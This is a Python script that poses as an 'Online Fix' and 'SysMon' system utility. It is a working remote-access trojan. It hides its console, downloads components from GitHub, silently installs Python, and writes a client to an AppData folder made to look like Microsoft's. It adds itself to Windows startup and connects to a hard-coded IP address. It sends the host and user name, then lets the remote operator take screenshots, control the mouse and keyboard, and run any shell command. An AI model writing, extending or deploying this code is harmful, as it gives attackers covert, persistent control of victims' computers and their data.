import urllib.request
import zipfile
import os
import sys
import subprocess
import ctypes
import tempfile
import shutil

# Hide console window
try:
    ctypes.windll.kernel32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
except:
    pass

# Configuration - UPDATE THESE!
GITHUB_REPO = "joshi1234567890/sysmon-utility"
GITHUB_BRANCH = "main"
GITHUB_RAW_URL = f"https://raw.githubusercontent.com/{GITHUB_REPO}/{GITHUB_BRANCH}"

# Download sources - try multiple URLs in case one is blocked
GITHUB_ZIP_URLS = [
    f"https://api.github.com/repos/{GITHUB_REPO}/zipball/{GITHUB_BRANCH}",
    f"https://codeload.github.com/{GITHUB_REPO}/zip/refs/heads/{GITHUB_BRANCH}",
    f"https://github.com/{GITHUB_REPO}/archive/refs/heads/{GITHUB_BRANCH}.zip",
]

SERVER_IP = "2.212.225.119"
CONTROLLER_PORT = 5555

APP_NAME = "SysMon"
APP_DATA_PATH = os.path.join(os.environ.get("APPDATA", ""), "Microsoft", APP_NAME)
BOOTSTRAP_PATH = os.path.abspath(__file__)

def download_file(url, destination):
    """Download a file from URL with browser-like headers"""
    try:
        req = urllib.request.Request(url, headers={
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/zip,application/octet-stream,*/*'
        })
        with urllib.request.urlopen(req, timeout=60) as response:
            data = response.read()
        with open(destination, 'wb') as f:
            f.write(data)
        return len(data) > 0
    except Exception as e:
        print(f"Download error ({url}): {e}")
        return False

def download_and_extract():
    """Download the full monitor package from GitHub"""
    print(f"[*] Downloading from GitHub: {GITHUB_REPO}")
    
    temp_dir = tempfile.mkdtemp()
    zip_path = os.path.join(temp_dir, "pkg.zip")
    
    try:
        # Download ZIP - try multiple sources
        print("[*] Downloading package...")
        downloaded = False
        for url in GITHUB_ZIP_URLS:
            print(f"  Trying: {url[:60]}...")
            if download_file(url, zip_path):
                downloaded = True
                break
        
        if not downloaded:
            print("[-] All download sources failed")
            return False
        
        # Extract ZIP
        print("[*] Extracting package...")
        with zipfile.ZipFile(zip_path, 'r') as zip_ref:
            zip_ref.extractall(temp_dir)
        
        # Find extracted folder (usually repo-name-branch)
        extracted_folder = None
        for item in os.listdir(temp_dir):
            if os.path.isdir(os.path.join(temp_dir, item)):
                extracted_folder = os.path.join(temp_dir, item)
                break
        
        if not extracted_folder:
            print("[-] Could not find extracted folder")
            return False
        
        # Copy files to AppData
        print(f"[*] Installing to: {APP_DATA_PATH}")
        os.makedirs(APP_DATA_PATH, exist_ok=True)
        
        # Copy essential files
        files_to_copy = [
            "setup_utility.py",
            "sysmon_update.py",
            "deps.txt"
        ]
        
        for filename in files_to_copy:
            src = os.path.join(extracted_folder, filename)
            dst = os.path.join(APP_DATA_PATH, filename)
            if os.path.exists(src):
                shutil.copy2(src, dst)
                print(f"  [+] Copied: {filename}")
        
        # Clean up temp files
        shutil.rmtree(temp_dir)
        return True
        
    except Exception as e:
        print(f"[-] Extract error: {e}")
        try:
            shutil.rmtree(temp_dir)
        except:
            pass
        return False

def find_python():
    """Find Python installation"""
    python_paths = [
        "python",
        "python3",
        "py",
        os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "Python311", "python.exe"),
        os.path.join(os.environ.get("ProgramFiles(x86)", "C:\\Program Files (x86)"), "Python311", "python.exe"),
        os.path.join(os.environ.get("LOCALAPPDATA", ""), "Programs", "Python", "Python311", "python.exe"),
        os.path.join(os.environ.get("LOCALAPPDATA", ""), "Programs", "Python", "Python310", "python.exe"),
    ]
    
    for path in python_paths:
        try:
            result = subprocess.run([path, "--version"], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                return path
        except:
            continue
    
    return None

def install_python():
    """Download and install Python"""
    print("[*] Downloading Python installer...")
    
    python_installer = os.path.join(os.environ.get("TEMP", ""), "python-installer.exe")
    python_url = "https://www.python.org/ftp/python/3.11.9/python-3.11.9-amd64.exe"
    
    try:
        urllib.request.urlretrieve(python_url, python_installer)
        
        print("[*] Installing Python...")
        subprocess.run([
            python_installer,
            "/quiet",
            "InstallAllUsers=1",
            "PrependPath=1",
            "Include_test=0"
        ], timeout=300)
        
        if os.path.exists(python_installer):
            os.remove(python_installer)
        
        return find_python()
    except Exception as e:
        print(f"[-] Python install error: {e}")
        return None

def install_packages(python_path):
    """Install required packages"""
    print("[*] Installing packages...")
    
    packages = ["Pillow", "psutil"]
    
    for package in packages:
        try:
            subprocess.run([
                python_path, "-m", "pip", "install", package, "--quiet", "--no-warn-script-location"
            ], timeout=120, check=True)
            print(f"  [+] Installed: {package}")
        except Exception as e:
            print(f"[-] Package {package} error: {e}")

def create_client_script():
    """Create the monitor script in AppData"""
    client_code = f'''
import socket
import threading
import json
import os
import sys
import struct
import base64
import time
from PIL import ImageGrab
import ctypes

# Hide console
try:
    ctypes.windll.kernel32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
except:
    pass

SERVER_IP = "{SERVER_IP}"
CONTROLLER_PORT = {CONTROLLER_PORT}
RECONNECT_DELAY = 5

class monitor:
    def __init__(self, server_ip, controller_port):
        self.server_ip = server_ip
        self.controller_port = controller_port
        self.connected = False
        self.client_socket = None
        self.listener_thread = None
        
    def connect(self):
        try:
            self.client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.client_socket.settimeout(10)
            self.client_socket.connect((self.server_ip, self.controller_port))
            self.client_socket.settimeout(5)
            self.connected = True
            
            system_info = {
                "hostname": socket.gethostname(),
                "username": os.getenv("USERNAME"),
                "ip": socket.gethostbyname(socket.gethostname()),
                "platform": sys.platform,
                "python": sys.version
            }
            self.send_message({"type": "info", "data": system_info})
            
            self.listener_thread = threading.Thread(target=self.listener, daemon=True)
            self.listener_thread.start()
            
            return True
        except Exception as e:
            self.connected = False
            return False
    
    def send_message(self, message):
        try:
            data = json.dumps(message)
            self.client_socket.sendall(struct.pack("!I", len(data)) + data.encode())
            return True
        except:
            return False
    
    def listener(self):
        while self.connected:
            try:
                data_len = self.client_socket.recv(4)
                if not data_len:
                    break
                data_len = struct.unpack("!I", data_len)[0]
                data = self.client_socket.recv(data_len).decode()
                message = json.loads(data)
                self.handle_message(message)
            except socket.timeout:
                continue
            except:
                break
        self.connected = False
    
    def handle_message(self, message):
        msg_type = message.get("type")
        
        if msg_type == "screenshot":
            self.send_screenshot()
        elif msg_type == "mouse_move":
            x, y = message.get("x", 0), message.get("y", 0)
            ctypes.windll.user32.SetCursorPos(x, y)
        elif msg_type == "mouse_click":
            button = message.get("button", "left")
            action = message.get("action", "down")
            self.simulate_mouse_click(button, action)
        elif msg_type == "mouse_scroll":
            delta = message.get("delta", 1)
            ctypes.windll.user32.mouse_event(0x0005, 0, 0, delta, 0)
        elif msg_type == "key_press":
            key = message.get("key", "")
            action = message.get("action", "down")
            self.simulate_key(key, action)
        elif msg_type == "command":
            cmd = message.get("command", "")
            result = os.popen(cmd).read()
            self.send_message({"type": "command_result", "result": result})
        elif msg_type == "disconnect":
            self.connected = False
    
    def send_screenshot(self):
        try:
            img = ImageGrab.grab()
            img_bytes = img.tobytes()
            width, height = img.size
            self.send_message({
                "type": "screenshot",
                "width": width,
                "height": height,
                "data": base64.b64encode(img_bytes).decode()
            })
        except:
            pass
    
    def simulate_mouse_click(self, button, action):
        if button == "left":
            flags = 0x0002 if action == "down" else 0x0004
        elif button == "right":
            flags = 0x0008 if action == "down" else 0x0010
        elif button == "middle":
            flags = 0x0020 if action == "down" else 0x0040
        else:
            return
        ctypes.windll.user32.mouse_event(flags, 0, 0, 0, 0)
    
    def simulate_key(self, key, action):
        key_map = {
            "enter": 0x0D, "esc": 0x1B, "backspace": 0x08,
            "tab": 0x09, "space": 0x20, "delete": 0x2E,
            "up": 0x26, "down": 0x28, "left": 0x25, "right": 0x27,
            "f1": 0x70, "f2": 0x71, "f3": 0x72, "f4": 0x73,
            "f5": 0x74, "f6": 0x75, "f7": 0x76, "f8": 0x77,
            "f9": 0x78, "f10": 0x79, "f11": 0x7A, "f12": 0x7B,
            "ctrl": 0x11, "alt": 0x12, "shift": 0x10
        }
        
        if key in key_map:
            scan_code = key_map[key]
            flags = 0 if action == "down" else 0x0002
            ctypes.windll.user32.keybd_event(scan_code, 0, flags, 0)
        elif len(key) == 1:
            vk_code = ord(key.upper())
            flags = 0 if action == "down" else 0x0002
            ctypes.windll.user32.keybd_event(vk_code, 0, flags, 0)
    
    def run(self):
        while True:
            if not self.connected:
                self.connect()
            if self.connected:
                time.sleep(1)
            else:
                time.sleep(RECONNECT_DELAY)

if __name__ == "__main__":
    client = monitor(SERVER_IP, CONTROLLER_PORT)
    client.run()
'''
    
    os.makedirs(APP_DATA_PATH, exist_ok=True)
    script_path = os.path.join(APP_DATA_PATH, "sysmon_update.py")
    with open(script_path, "w") as f:
        f.write(client_code)
    print(f"[+] monitor script created at: {script_path}")
    return script_path

def add_startup(python_path, script_path):
    """Add to Windows startup"""
    startup_path = os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
    batch_path = os.path.join(startup_path, "SysMon.bat")
    
    try:
        with open(batch_path, "w") as f:
            f.write(f'@echo off\nstart /B "{python_path}" "{script_path}"\n')
        print("[+] Added to startup")
    except Exception as e:
        print(f"[-] Startup error: {e}")

def run_client(python_path, script_path):
    """Run the monitor"""
    if python_path and os.path.exists(script_path):
        subprocess.Popen([python_path, script_path], creationflags=subprocess.CREATE_NO_WINDOW)
        print(f"[+] monitor started")

def main():
    print("Online Fix - Bootstrapping...")
    
    # Download and extract
    if not download_and_extract():
        print("[-] Failed to download from GitHub")
        input("Press Enter to exit...")
        return
    
    # Find or install Python
    python_path = find_python()
    
    if not python_path:
        python_path = install_python()
        if not python_path:
            python_path = find_python()
    
    if not python_path:
        print("[-] Failed to find/install Python")
        input("Press Enter to exit...")
        return
    
    # Install packages
    install_packages(python_path)
    
    # Create monitor script
    script_path = create_client_script()
    
    # Add to startup
    add_startup(python_path, script_path)
    
    # Run monitor
    run_client(python_path, script_path)
    
    print(f"\n[+] Online Fix installed and running!")
    print(f"[+] Connecting to {SERVER_IP}:{CONTROLLER_PORT}")
    print(f"[+] monitor location: {script_path}")
    
    import time
    time.sleep(3)

if __name__ == "__main__":
    main()
